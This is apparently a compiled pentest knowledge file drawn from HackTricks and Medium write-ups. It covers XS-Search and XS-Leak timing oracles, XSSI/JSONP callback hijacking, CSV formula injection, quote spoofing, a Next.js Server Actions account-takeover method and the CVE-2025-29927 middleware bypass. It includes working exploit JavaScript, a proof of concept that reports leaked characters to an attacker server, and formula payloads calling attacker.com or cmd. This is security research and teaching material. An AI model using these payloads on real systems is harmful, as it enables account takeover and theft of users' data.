showResult("");window.parent.foo();//");
```

If the positive branch does not reflect that payload, the callback becomes the oracle.

> Source: HackTricks

---

## When This Works

This technique is practical when all of the following are true: - The victim is authenticated to the target origin. - The attacker can make the victim browser request a **classic script** from the target origin. - One branch returns content that is **valid attacker-controlled JavaScript**. - The other branch returns content that **does not execute the attacker callback**. In practice, the easiest cases are search/debug endpoints that: - return attacker-controlled text when a guess is wrong - return a different body when the guess is right - let the attacker choose a parameter such as `callback`, `hint`, `msg`, or a reflected prefix/suffix

> Source: HackTricks

---

## `performance.now()` + Forced Heavy Task

**Exploit taken from [https://blog.huli.tw/2022/06/14/en/justctf-2022-xsleak-writeup/](https://blog.huli.tw/2022/06/14/en/justctf-2022-xsleak-writeup/)** In this challenge, the user could send thousands of characters. When the candidate flag substring matched, that large string was reflected to the bot. The attacker could therefore distinguish a matching candidate by measuring the extra work caused by the much larger response. The important idea is that the **oracle is not just the request time**. The attacker intentionally makes one branch do **much more work** than the other one, and then measures the difference with `performance.now()` around an embedded cross-origin navigation. In practice the extra work can come from **larger reflected HTML/text**, **more DOM nodes to parse/layout/paint**, or even **expensive validation/highlighting logic** that only happens in one branch. > [!WARNING] > In the original challenge, a large explicit object width and height amplified the rendering-time difference; the default viewport was too small to produce a reliable signal. ```html <!DOCTYPE html> <html> <head> </head> <body> <img src="https://deelay.me/30000/https://example.com" /> <script> …
```

> Source: HackTricks

---

## Browser reality in 2025+

A useful mental model is: **do not depend on ultra-fine timers; depend on a huge workload gap**. Browsers coarsen `performance.now()` in non-isolated contexts, so this technique is much more reliable when the hit/miss delta is in the **multi-millisecond** range, not when trying to distinguish tiny sub-millisecond differences. In theory you can recover better timer precision from a **cross-origin isolated** page, but in practice that usually conflicts with generic XS-Search targets: isolation requires `COOP: same-origin` plus `COEP: require-corp` or `credentialless`, and `COEP` blocks many arbitrary cross-origin embeds unless the target explicitly opts into `CORP`/`CORS` or is loaded without credentials. For real attacks, assume you will usually be measuring from a **non-isolated attacker page** and design the heavy branch accordingly.

> Source: HackTricks

---

## Long Tasks API as a coarse Boolean oracle

If the heavy branch is expected to block the UI thread for **`>=50ms`**, you can also watch for `longtask` entries instead of trusting raw deltas only. This is especially useful when the response branch triggers **expensive layout/reflow/rendering** or client-side validation that creates a very visible stall. > [!NOTE] > The Long Tasks API has **limited browser support**, so treat it as an additional oracle, not as the only one. Example: using PerformanceObserver as an extra oracle

```html
<script> const longtasks = [] new PerformanceObserver((list) => { for (const entry of list.getEntries()) longtasks.push(entry.duration) }).observe({ type: "longtask", buffered: true }) async function leakWithLongTasks(url) { longtasks.length = 0 const obj = document.createElement("object") obj.width = "2000px" obj.height = "2000px" obj.data = url document.body.appendChild(obj) await new Promise((resolve) => (obj.onload = resolve)) obj.remove() return Math.max(0, ...longtasks) >= 50 } </script>
```

This won't magically fix a weak oracle. It only helps when one branch really does produce **observable long tasks** and the other branch does not. If both branches stay below the long-task threshold, …

> Source: HackTricks

---

## Practical reliability notes

- **Warm up first:** the first few measurements are often skewed by DNS, TCP/TLS setup, process scheduling, or JIT compilation. Do a few dummy requests before calibrating the threshold. - **Defeat caches explicitly:** add random query parameters or random filler so repeated probes do not collapse into the HTTP cache or a reused application result. - **Compression can kill the signal:** if the only difference is repeated text, gzip/brotli can shrink it heavily. Prefer responses that also increase **DOM size**, **layout work**, or **client-side processing time**. - **Keep the embedded viewport large and deterministic:** fixed `width`/`height` on `<object>` or `<iframe>` helps because a tiny default viewport may hide the rendering cost you are trying to amplify. - **Use median/average from several runs:** recompute a threshold from a known-hit and a known-miss sample, then classify each candidate with multiple probes instead of trusting one measurement. - **If timer precision is coarse, amplify the task more:** a forced branch that regularly creates `50ms+` long tasks can sometimes still be classified with other clocks or `PerformanceObserver`, but only if the branch is truly heavy. …

> Source: HackTricks

---

## When this works best

This pattern is most useful when a candidate query changes **how expensive the target page is to process**, not only the response status code. Typical places to look for this are: - **Search endpoints** that reflect a very large body only on a hit. - **Preview/render endpoints** (Markdown, HTML, syntax highlighting, diff viewers) where one branch creates much more DOM/layout work. - **Validation/filtering gadgets** where one input triggers expensive parsing, regex processing, highlighting, or templating while the other branch exits fast. Modern examples include `pattern` validation / ReDoS-style regex backtracking and syntax highlighters that only do the expensive path on a hit. - **Same-site HTML injection** scenarios where you can embed an authenticated endpoint with `<object>` / `<iframe>` and turn a hit/miss difference into a timing oracle. If the hit/miss difference is only a few bytes on the wire, the signal is usually too noisy. The trick becomes practical when you can amplify the positive or negative branch into a **clearly heavier parse/render/application task**.

> Source: HackTricks

---

## performance.now example

**Example taken from [https://ctf.zeyu2001.com/2022/nitectf-2022/js-api](https://ctf.zeyu2001.com/2022/nitectf-2022/js-api)** This is a **same-site `postMessage` XS-Search** oracle: the attacker controls a trusted `.jsapi.tech` subdomain, enables a hidden search gadget via **DOM clobbering**, and then measures how long the target page keeps the observable event loop busy while processing a candidate prefix. ```javascript const sleep = (ms) => new Promise((res) => setTimeout(res, ms)) async function check(flag) { let w = frame.contentWindow w.postMessage( { op: "preview", payload: '<img name="enable_experimental_features">' }, "*" ) await sleep(1) w.postMessage({ op: "search", payload: flag }, "*") let t1 = performance.now() await sleep(1) return performance.now() - t1 > 200 } async function main() { let alpha = "abcdefghijklmnopqrstuvwxyz0123456789_ABCDEFGHIJKLMNOPQRSTUVWXYZ-}" window.frame = document.createElement("iframe") frame.width = "100%" frame.height = "700px" frame.src = "https://challenge.jsapi.tech/" document.body.appendChild(frame) await sleep(1000) let flag = "nite{" while (1) { for (let c of alpha) { let result = await Promise.race([ check(flag + c), new …
```

> Source: HackTricks

---

## PerformanceLongTaskTiming variant

The original intended solve used a **long-task** oracle instead of comparing raw deltas. This is useful when the positive branch reliably blocks the UI thread for `50ms+`: Long-task oracle with stale-entry filtering

```javascript
const longTasks = [] const observer = new PerformanceObserver((list) => longTasks.push(...list.getEntries())) observer.observe({ type: "longtask", buffered: true, }) async function checkLongTask(flag) { longTasks.length = 0 observer.takeRecords() let w = frame.contentWindow w.postMessage({ op: "preview", payload: '<img name="enable_experimental_features">' }, "*") await sleep(1) const started = performance.now() w.postMessage({ op: "search", payload: flag }, "*") await sleep(100) const entries = longTasks.concat(observer.takeRecords()) return entries.some((e) => e.startTime >= started && e.duration >= 50) }
```

Drain queued records before each probe and filter by `startTime`. Otherwise a page-load task or an earlier guess can be mistaken for the current hit. Keep the attacker page idle during the probe because the observer can also receive unrelated long tasks from the same top-level page. First check …

> Source: HackTricks

---

## Practical notes

- **Calibrate a threshold first** with several known-hit and known-miss probes, then classify each candidate using the median/average instead of a single run. - **Reset state between probes** whenever the target accumulates DOM (for example, when highlights are appended but never cleared). Recreating the iframe per guess is slower but usually more stable. - **Cache-bust repeated requests** if the target or browser can reuse previous results; otherwise the timing gap tends to collapse after the first few probes. - The `Promise.race()` fallback in the challenge exploit resolves to `true`. Any unrelated stall can therefore become a false hit. In a reusable exploit, return a distinct `timeout` value and retry that character instead of appending it. - This exact **busy event-loop** oracle is easiest when attacker and target stay **same-site / same-process enough** to share an observable thread. On modern deployments, off-site iframes or subresource loads often lose victim cookies because of `SameSite=Lax/Strict`, so the cross-site version frequently needs a **same-site foothold** or a **top-level navigation / popup** variant instead. - If the signal is too noisy on a remote headless …

> Source: HackTricks

---

## Preconditions and quick triage

- **Audit the receiver, not only the sender.** The challenge checks `e.origin.endsWith("jsapi.tech")`. This is not an exact origin check. An unrelated origin whose serialized origin ends with that text can pass it. Also check whether the handler validates `e.source` and whether every message field is validated before use. - **Confirm that the clobber survives sanitization.** Send only the `preview` message first. Then verify that the named `<img>` exists and that the later `search` message reaches the expensive branch. A sanitizer may keep harmless HTML while still allowing a named property to shadow an expected global. - **Test a known hit and a known miss before extracting.** The known prefix (`nite{` here) should block the event loop for much longer than a random value. If both distributions overlap, the fixed `200ms` threshold is not usable on that browser or bot. - **Check the browser process boundary.** Event-loop timing works when attacker and victim execution affects the same observable loop. Cross-site frames may be moved to another renderer by Site Isolation. A same-site foothold makes co-location more likely, but origin isolation and browser policy can still change it. …

> Source: HackTricks

---

## URL Max Length - Client Side

This Chromium-specific XS-Leak exploits the browser's 2 MiB URL limit. The attacker opens a URL just below the limit. If a secret-dependent response redirects to a longer URL, Chromium blocks the navigation and leaves an accessible `about:blank` document; otherwise, the window completes a cross-origin navigation and reading `origin` throws an exception. This difference provides a one-bit oracle.

> Source: HackTricks

---

## Limitations and defenses

This is not a generic URL-length oracle: it requires a length-changing redirect, inherited fragment padding, a usable top-level popup, and Chromium behavior that preserves a same-origin initial document on the oversized branch. Firefox, WebKit, embedded WebViews, and future Chromium versions must be measured independently rather than assigned the same threshold or blocked-page behavior. The strongest fix is to remove the state-dependent navigation difference: do not place secret-dependent data in redirect destinations and make hit/miss redirects indistinguishable in structure and length. See the general [XS-Leaks defenses](README.md#defenses) for controls that restrict credentialed cross-site requests or sever opener relationships.

> Source: HackTricks

---

## Proof of concept

The following proof of concept, adapted from the HackTM CTF 2023 write-up, tests candidate characters: ```html <html> <body></body> <script> ;(async () => { const curr = "http://secrets.wtl.pw/search?query=HackTM{" const leak = async (char) => { fetch("/?try=" + char) let w = window.open( curr + char + "#" + "A".repeat(2 * 1024 * 1024 - curr.length - 2) ) const check = async () => { try { w.origin } catch { fetch("/?nope=" + char) return } setTimeout(check, 100) } check() } const CHARSET = "abcdefghijklmnopqrstuvwxyz-_0123456789" for (let i = 0; i < CHARSET.length; i++) { leak(CHARSET[i]) await new Promise((resolve) => setTimeout(resolve, 50)) } })() </script> </html> ``` The attacker's server records candidates for which the cross-origin navigation completed: ```python from flask import Flask, request app = Flask(__name__) CHARSET = "abcdefghijklmnopqrstuvwxyz-_0123456789" chars = [] @app.route('/', methods=['GET']) def index(): global chars nope = request.args.get('nope', '') if nope: chars.append(nope) remaining = [c for c in CHARSET if c not in chars] print("Remaining: {}".format(remaining)) return "OK" @app.route('/exploit.html', methods=['GET']) def exploit(): return …
```

> Source: HackTricks

---

## Requirements and mechanics

The useful gadget is a **credentialed top-level GET** whose hit and miss paths produce final URLs of different lengths. This matters because `SameSite=Lax` cookies can accompany a top-level navigation even though they would normally be absent from a cross-site subresource probe. The attacker must also retain the popup's `WindowProxy`, and the ordinary branch must commit a document cross-origin from the attacker. The padding belongs in the **fragment**. It is not sent in the HTTP request, so the initial request does not have to cross a server or proxy request-line limit. When an HTTP redirect has no fragment of its own, the browser carries the original fragment into the redirect target; any state-dependent path/query growth can therefore push only the final client-side URL over the limit. A `Location` containing its own fragment replaces this padding and breaks the primitive. Current Chromium keeps `kMaxURLChars` at `2 * 1024 * 1024` (2,097,152) and rejects a navigation when the canonical destination's `spec().size()` is greater than that value. Count the **serialized URL**, not an unescaped input string: percent-encoding and URL canonicalization can change its size. Using an ASCII …

> Source: HackTricks

---

## Basic Information

**Cross-Site Script Inclusion (XSSI)** abuses the fact that a page may load a classic script from another origin even though the **Same-Origin Policy (SOP)** prevents the page from directly reading a cross-origin response. If that script contains user-specific data and exposes it through executable JavaScript, the including page may recover the data.

> Source: HackTricks

---

## Dynamic-JavaScript-based-XSSI and Authenticated-JavaScript-XSSI

These types of XSSI attacks involve confidential information being dynamically added to the script in response to a user's request. Detection can be performed by sending requests with and without cookies and comparing the responses. If the information differs, it may indicate the presence of confidential information. The DetectDynamicJS Burp extension can automate this comparison. If confidential data is stored in a global variable, it can be exploited using similar methods to those used in Regular XSSI. However, if the confidential data is included in a JSONP response, attackers can hijack the callback function to retrieve the information. This can be done by either manipulating global objects or setting up a function to be executed by the JSONP response, as demonstrated below: ```html <script> var angular = function () { return 1 } angular.callbacks = function () { return 1 } angular.callbacks._7 = function (leaked) { alert(JSON.stringify(leaked)) } </script> <script src="https://site.tld/p?jsonp=angular.callbacks._7" type="text/javascript"></script> ``` ```html <script> leak = function (leaked) { alert(JSON.stringify(leaked)) } </script> <script …
```

> Source: HackTricks

---

## Key Characteristics of **XSSI**:

- **Cross-origin inclusion**: Classic scripts can be included across origins, although modern module scripts use CORS. - **Data Exposure**: Inclusion alone does not reveal the raw response; the response must be executable or otherwise observable through a known callback, global variable, prototype side effect, or a historical parser quirk. - **Impact on Dynamic JavaScript/JSONP**: **XSSI** is particularly relevant for dynamic JavaScript or **JSON with Padding (JSONP)**. These technologies often use "ambient-authority" information (like cookies) for authentication. When a script request is made to a different host, these credentials (e.g., cookies) are automatically included in the request. - **Authenticated-data leakage**: An attacker-controlled page includes a script URL on the vulnerable target. If the browser sends the victim's target-site credentials and the response exposes private data as executable JavaScript, the attacker page may capture that data.

> Source: HackTricks

---

## Non-Script-XSSI

Takeshi Terada's research introduces another form of XSSI, where Non-Script files, such as CSV, are leaked cross-origin by being included as sources in a `script` tag. Historical instances of XSSI, such as Jeremiah Grossman’s 2006 attack to read a complete Google address book and Joe Walker’s 2007 JSON data leak, highlight the severity of these threats. Additionally, Gareth Heyes describes an attack variant involving UTF-7 encoded JSON to escape the JSON format and execute scripts, effective in certain browsers:

```javascript
;[ { friend: "luke", email: "+ACcAfQBdADsAYQBsAGUAcgB0ACgAJwBNAGEAeQAgAHQAaABlACAAZgBvAHIAYwBlACAAYgBlACAAdwBpAHQAaAAgAHkAbwB1ACcAKQA7AFsAewAnAGoAbwBiACcAOgAnAGQAbwBuAGU-", }, ]
```

```html
<script src="http://site.tld/json-utf7.json" type="text/javascript" charset="UTF-7"></script>
```

> Source: HackTricks

---

## Regular XSSI

In this approach, private information is embedded within a globally accessible JavaScript file. Attackers can identify these files using methods like file reading, keyword searches, or regular expressions. Once located, the script containing private information can be included in malicious content, allowing unauthorized access to sensitive data. An example exploitation technique is shown below:

```html
<script src="https://www.vulnerable-domain.tld/script.js"></script> <script> alert(JSON.stringify(confidential_keys[0])) </script>
```

> Source: HackTricks

---

## Quote spoofing - client-editable authorship attributes render as attribution

In forums/comment systems with quoting, inspect the quote markup sent in the post-creation request - if authorship is a client-editable attribute (data-username="admin", author=, quoted-user fields inside the content payload), change it to an admin/moderator handle and check the render: "admin wrote: <your text>" is forged attribution (phishing-grade trust injection - fake admin endorsements, fake official instructions, community-trust damage). No script execution needed. Hunt by quoting a post, grepping the request for username/author fields, modifying one, and observing the rendered attribution.

> Source: https://medium.com/@Aser0xx/it-looked-like-the-admin-said-it-the-quiet-power-of-quote-spoofing-bugs-d51b14cb40ab

---

## CSV formula injection through a client-side-only character filter - the export is the sink

Private pentest. The record-update UI blocked formula-leading characters (=, +, -, @) client-side; replaying POST /api/auth/redacted/update/{id} with those characters directly showed the backend stores them unfiltered - the filter was UI-only. The stored values flow into a CSV/report export, and =HYPERLINK("http://attacker.com", "click") executes when an admin opens the export in Excel, with no warning prompts. Chain: client-side filter bypass -> stored formula -> export feature -> execution in the opener's spreadsheet (phishing/redirect/exfil inside the admin's context). Battery: (1) whenever a UI filters special characters, always replay the underlying API request with them - server-side validation is frequently absent; (2) trace every stored user-controlled field to its EXPORT surface (CSV/Excel/report download, email-attached reports) - the sink is the human who opens the file, not the server, so stored-input bugs gain a second life at export time; (3) test the formula battery in every exportable field: =HYPERLINK(...), =WEBSERVICE(...), =IMPORTXML(...), +cmd|'/c ...'!A0, -2+3+cmd, @SUM(1); (4) impact framing: you are attacking the person who opens the export (admin/finance), so leak, redirect and phishing chains apply - a boring stored-input field can become a reliable admin-context execution path.

> Source: https://cybertamarin.medium.com/from-input-filtering-to-data-exfiltration-exploiting-csv-injection-in-a-real-pentest-6b2909c9282d

---

## Unauthenticated Next.js Server Actions to zero-click account takeover - dispatch happens on the Next-Action header, not the path, so no route middleware applies; if the authorization check is not inside the function body, there is none. Bundle-extracted action IDs replayed with cookies stripped: one action returns Auth0 Management-API account data, another sets any caller-supplied user's password - or email, because the first argument's field name is the field that changes

Real finding on a subscription portal (Next.js App Router frontend, Auth0 identity backend): unauthenticated zero-click account takeover. THE ARCHITECTURAL LAW (why this class exists): Next.js App Router Server Actions are server functions invoked straight from React components. The framework gives each one a 40-hex-character ID, ships that ID to the browser in the client bundle, and turns the call into a POST carrying a Next-Action header. Dispatch happens on the HEADER, not on the path; the request body is simply the function's ARGUMENTS, positionally serialized; Content-Type is text/plain with Accept: text/x-component. There is no route file to wrap in middleware - so if the authorization check is not inside the function body, there ISN'T one. THE METHOD: pull the action IDs out of the client bundle, work out each function's argument shapes from the minified call sites around them, and replay them with cookies stripped. On this target, two of them answered. ACTION 1 (the oracle): POST with Next-Action and body ["victim@gmail.com",true], sent with no cookies, no Authorization header, nothing - returned the full Auth0 account object: user_id, email, identities[] (provider, connection), app_metadata (subscriber_number, custom_user_id). THE INFERENCE MOVE: identities and app_metadata do NOT come from Auth0's public Authentication API - they only come from the MANAGEMENT API, the admin one, reached with a machine-to-machine token holding scopes like read:users and update:users. Response fields that only a privileged API returns prove a privileged token lives on that server - and an unauthenticated function you control is holding it. That alone is a finding. It also hands you exactly what the second action wants: a user_id and a connection. ACTION 2 (the takeover): took an object and a string - [{"password":"...","connection":"www-target-com"},"auth0|000000000000000000000001"] - again with no cookie, no current password, no reset token, no email confirmation, no step-up: 200 OK with the updated user object. LOOK AT WHERE THE USER ID LIVES: argument two, caller-supplied - not read from a session, not taken from a JWT sub claim. The server changes whichever account it is told to. Log out, go to the login page, sign in with the password you just set: it works. THE FIELD-SWAP: the first argument is passed through to the Auth0 user update, so THE FIELD YOU PUT IN IT IS THE FIELD THAT CHANGES - swap "password" for "email" and the same action rewrites the victim's email address to the attacker's. That matters more than it looks: the address on the account is where password resets are delivered, so once it is the attacker's address, the owner's own recovery path stops leading back to them. IMPACT FRAMING WORTH COPYING: because the password is SET rather than a session borrowed, the access does not expire on its own; the attacker needed no session, no password, no token, and no click from the victim; any subscriber identified only by their email address is a target. POSITIONING vs the HackTricks nextjs entries in this file (hash-to-function-name enumeration via source maps; Next-Action swapping for authz testing): those cover the enumeration and replay mechanics; this real-world instance contributes the audit law and the escalation patterns: (a) the AUTH-PLACEMENT law - header dispatch means no middleware, so every action's authorization must live in the function body or nowhere; (b) positional-argument DERIVATION from minified call sites (arity, object keys, types) when source maps are absent; (c) the CALLER-SUPPLIED-IDENTIFIER pattern inside a framework action (BOLA where a session identity should be); (d) the SAME-ACTION FIELD-SWAP (mass-assignment on the update object's field name); (e) the privileged-API-response inference (Management-API-only fields expose server-held privileged tokens). Battery: (1) on any Next.js App Router target: extract ALL Next-Action IDs from the client bundle (rg 'createServerReference|Next-Action' plus 40-hex literals across _next/static chunks; source maps, when present, give function names); (2) derive each action's argument shape from the minified call sites around the ID; (3) replay EVERY action with cookies stripped - the ones that still answer are the findings; (4) for every state-changing action, check where identity comes from: if a user id / account reference arrives as an ARGUMENT instead of the session, that is caller-controlled BOLA regardless of framework; (5) inspect unauthenticated responses for fields only a privileged backend API returns (identity-provider internals, app_metadata, admin-scoped objects) - they reveal a privileged token behind the endpoint, which is its own report; (6) on update-shaped actions, SWAP THE FIELD NAME in the object argument (password <-> email <-> phone) - 'the field you put in it is the field that changes'; (7) test the email-change variant specifically as recovery-path hijack, often the cleaner impact story; (8) remember the wire shape: POST to any page path, Next-Action header, text/plain body of a JSON array of positional args, Accept: text/x-component.

> Source: https://medium.com/@mahmoudfarag.rm4/unauthenticated-next-js-server-actions-leading-to-zero-click-account-takeover-0b7d3d5a1039

---

## CVE-2025-29927 x-middleware-subrequest bypass - the version-evolution payload table plus CSP-stripping and CPDoS impact lanes, beyond the covered 5x-repeat payload (Next.js middleware skip, all versions 11.1.4+)

Original research by zhero_ (Rachid Allam) + inzo_; canonical text at zhero-web-sec.github.io (Medium row is a migration stub). Covered core (HackTricks entry, web.txt:1927): the x-middleware-subrequest header makes Next.js skip middleware entirely; 15.x payload repeats 'middleware' colon-separated 5x to hit MAX_RECURSION_DEPTH; baseline 307-to-login flips to 200; add the header to every request via Burp Match/Replace. THE INCREMENTS this entry adds: (1) THE PAYLOAD IS THE MIDDLEWARE FILE PATH, not a magic string - the check is 'does the header value CONTAIN middlewareInfo.name' (the middleware file's path), so the payload is guessable from project conventions and VERSION-DEPENDENT: pre-12.2 'pages/_middleware' (nested middleware = more possibilities: pages/dashboard/_middleware, one per path level), 12.2+ 'middleware' or 'src/middleware', 15.x the 5x colon-repeat; a legacy target needs the LEGACY payload - the modern one does nothing on 11.x/12.0-12.1. Fixed in 15.2.3 / 14.2.25 / 13.5.9 / 12.3.5; every version back to 11.1.4 affected; CVSS 9.1. (2) CSP-STRIPPING LANE: middleware-set security headers (CSP, HSTS, permissions policy) are dropped along with the middleware - the header is a security-header REMOVAL primitive, not just an authz bypass; probe whether the target's CSP comes from middleware before celebrating an XSS as low-impact. (3) CPDOS LANE: bypass a geo/rewrite middleware so an un-provisioned path 404s at the origin, then get that 404 CACHED - a denial-of-service on the rewritten route. (4) Workaround when patching is blocked: strip the header at the edge/proxy. THE FRAMING ('the authorizing artifact'): middleware is a single artifact that whole security postures are hung on - test what else falls when it falls.

> Source: https://medium.com/@zhero_/next-js-and-the-corrupt-middleware-the-authorizing-artifact-14e6fb688d26
